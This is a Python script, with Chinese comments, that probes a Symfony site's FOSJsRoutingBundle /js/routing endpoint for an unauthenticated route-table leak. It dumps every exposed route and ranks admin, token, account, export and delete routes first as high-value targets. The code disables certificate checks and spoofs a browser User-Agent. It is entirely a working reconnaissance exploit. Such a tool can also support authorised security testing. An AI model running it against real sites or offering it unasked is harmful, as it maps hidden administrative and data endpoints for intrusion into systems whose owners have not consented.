#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
FOSJsRoutingBundle (/js/routing) 未授权路由表读取与解析

用法:
    python3 fosrouting_dump.py https://<HOST> [--out routes.txt] [--path /js/routing]

判据:
    HTTP 200 且正文含 "fos.Router.setData(" -> 导出端点未鉴权
"""
import sys, re, json, argparse, urllib.parse

def fetch(host, path, cb="fos.Router.setData", timeout=20):
    url = host.rstrip("/") + path + "?callback=" + urllib.parse.quote(cb)
    import urllib.request, ssl
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    # 显式禁用环境代理，避免代理页造成假 200
    opener = urllib.request.build_opener(
        urllib.request.ProxyHandler({}),
        urllib.request.HTTPSHandler(context=ctx),
    )
    req = urllib.request.Request(url, headers={
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Accept": "*/*",
    })
    with opener.open(req, timeout=timeout) as r:
        return r.status, dict(r.headers), r.read().decode("utf-8", "replace")

def extract_json(body):
    m = re.search(r"fos\.Router\.setData\(\s*(\{.*\})\s*\)\s*;?\s*$", body, re.S)
    if not m:
        return None
    return json.loads(m.group(1))

def render_path(route, base_url=""):
    # tokens: [["text","/foo/"],["variable","/id",false,false]] 或 [["text","/x/"],["variable",["/id"],false,false]]
    out = []
    for tok in route.get("tokens", []):
        kind, val = tok[0], tok[1]
        if kind == "text":
            out.append(val)
        else:
            name = val[0] if isinstance(val, list) else val
            out.append("{" + name + "}")
    p = "".join(out)
    if not p.startswith("/"):
        p = "/" + p
    return (base_url or "") + p

KEY = re.compile(r"(admin|consola|console|backoffice|internal|pdf|xlsx|csv|export|download|"
                 r"save|update|delete|grant|auth|token|user|customer|cliente|cuenta|account)", re.I)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("--path", default="/js/routing")
    ap.add_argument("--out", default="routes.txt")
    a = ap.parse_args()

    st, hdrs, body = fetch(a.host, a.path)
    print("[*] %s%s -> HTTP %s, %d bytes, content-type=%s"
          % (a.host, a.path, st, len(body), hdrs.get("Content-Type", hdrs.get("content-type"))))
    if "fos.Router.setData(" not in body:
        print("[!] 正文不是 FOS 路由导出（可能是 SPA 回退页/ WAF 挑战页）。前 200 字节:")
        print(body[:200])
        return 1

    data = extract_json(body)
    if data is None:
        print("[!] 找到 setData 但 JSON 解析失败，检查 body 尾部")
        return 1

    base = data.get("base_url", "")
    routes = data.get("routes", {}) or {}
    print("[+] base_url=%r, routes=%d" % (base, len(routes)))

    rows = []
    for name, r in sorted(routes.items()):
        methods = ",".join(r.get("methods") or []) or "ANY"
        p = render_path(r, base)
        params = [t[1][0] if isinstance(t[1], list) else t[1]
                  for t in r.get("tokens", []) if t[0] == "variable"]
        rows.append((name, methods, p, params))

    rows.sort(key=lambda x: (0 if KEY.search(x[0] + " " + x[2]) else 1, x[0]))
    with open(a.out, "w", encoding="utf-8") as f:
        for name, methods, p, params in rows:
            line = "%s\t%s\t%s\t%s" % (name, methods, p, ",".join(params))
            f.write(line + "\n")
            print(line)
    print("[+] 已写出 %s（%d 条；高价值关键词路由已置顶）" % (a.out, len(rows)))
    return 0

if __name__ == "__main__":
    sys.exit(main())